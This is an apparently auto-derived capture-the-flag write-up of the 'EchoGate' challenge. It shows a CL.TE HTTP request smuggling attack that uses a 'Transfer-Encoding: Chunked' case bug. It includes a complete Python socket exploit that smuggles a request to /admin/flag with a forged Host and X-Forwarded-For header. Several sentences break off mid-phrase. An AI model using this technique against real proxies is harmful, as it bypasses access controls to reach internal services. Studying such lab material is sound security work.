# EchoGate — Transfer-Encoding: Chunked case bug to CL.TE smuggling

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-55808B58F360678D`
> Repository: tinhatinh/Africa-battleCTF-2026-Qualifier
> Original path: ECHOGATE.md
> Source: https://github.com/tinhatinh/Africa-battleCTF-2026-Qualifier/blob/aaf323c4d1b8c20fee00776090db5c59ca3c59aa/ECHOGATE.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Africa BattleCTF 2026 Qualifier
**Difficulty:** 

## Description

EchoGate — 132 points. EchoGate is a small internal API gateway: a public-facing proxy in front of a backend service that nobody is supposed to reach directly. The gateway only lets a narrow set of public routes through. Everything else is somebody else's problem. The gateway exposes a small allowlisted public surface. The backend behind it has an /admin/flag route that should only be reachable from an internal origin.

## Concept

EchoGate — 132 points. EchoGate is a small internal API gateway: a public-facing proxy in front of a backend service that nobody is supposed to reach directly. The gateway only lets a narrow set of public routes through. Everything else is somebody else's problem. The gateway exposes a small allowlisted public surface. The backend behind it has an /admin/flag route that should only be reachable from an internal origin.

## Objective

Reproduce the documented solution for EchoGate — Transfer-Encoding: Chunked case bug to CL.TE smuggling and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Gateway routing
- The framing bug
- Reaching the admin route
- Exploit

## Tools

python

## Phases

### analysis: Gateway routing

The front proxy only allows requests whose raw request-target starts with /api/. The backend router, however, matches the raw target exactly, so the only reachable public route is: It echoes the request body. A query string on the same path reaches the router as a different target and returns 404. The gateway rate-limits bursts at roughly 20 requests, refilling about one request every three seconds.

**Expected:** POST /api/echo

### analysis: The framing bug

The gateway correctly rejects requests that carry both Transfer-Encoding and Content-Length with: The check is case-sensitive on the value: it looks for exactly chunked. Sending: passes the gateway's check, while the backend's HTTP parser treats the value case-insensitively and switches to chunked framing. That is a CL.TE desync: the front proxy reads the body according to Content-Length; the backend reads it as chunked, stops at the 0\r\n\r\n terminator; everything after the terminator is parse

Documented artifact:
Transfer-Encoding: Chunked

**Expected:** 400 ambiguous framing

### analysis: Reaching the admin route

Smuggling a direct GET /admin/flag reaches the backend but returns: The origin check trusts Host and X-Forwarded-For. Adding both to the smuggled request satisfies it: The backend then returns 200 OK with the flag.

Documented artifact:
GET /admin/flag HTTP/1.1
Host: localhost
X-Forwarded-For: 127.0.0.1

**Expected:** 403 admin access requires internal origin

### exploitation: Exploit

The second response on the connection is the backend's answer to the smuggled request:

```python
import socket

HOST, PORT = "{target_ip}", 3005

smuggled = (
    b"GET /admin/flag HTTP/1.1\r\n"
    b"Host: localhost\r\n"
    b"X-Forwarded-For: 127.0.0.1\r\n"
    b"\r\n"
)

body = b"0\r\n\r\n" + smuggled

request = (
    b"POST /api/echo HTTP/1.1\r\n"
    b"Host: {target_ip}:3005\r\n"
    b"Content-Type: application/x-www-form-urlencoded\r\n"
    b"Transfer-Encoding: Chunked\r\n"
    + b"Content-Length: " + str(len(body)).encode() + b"\r\n"
    b"Connection: keep-alive\r\n"
    b"\r\n"
    + body
)

s = socket.create_connection((HOST, PORT), timeout=10)
s.sendall(request)

out = b""
while True:
    chunk = s.recv(4096)
    if not chunk:
        break
    out += chunk
print(out.decode(errors="replace"))
```

**Expected:** HTTP/1.1 200 OK
Content-Type: text/plain; charset=utf-8
Content-Length: 38

<REDACTED_FLAG>

## Source

- Repository: `tinhatinh/Africa-battleCTF-2026-Qualifier`
- Path: `ECHOGATE.md`
- Commit: `aaf323c4d1b8c20fee00776090db5c59ca3c59aa`
- URL: https://github.com/tinhatinh/Africa-battleCTF-2026-Qualifier/blob/aaf323c4d1b8c20fee00776090db5c59ca3c59aa/ECHOGATE.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
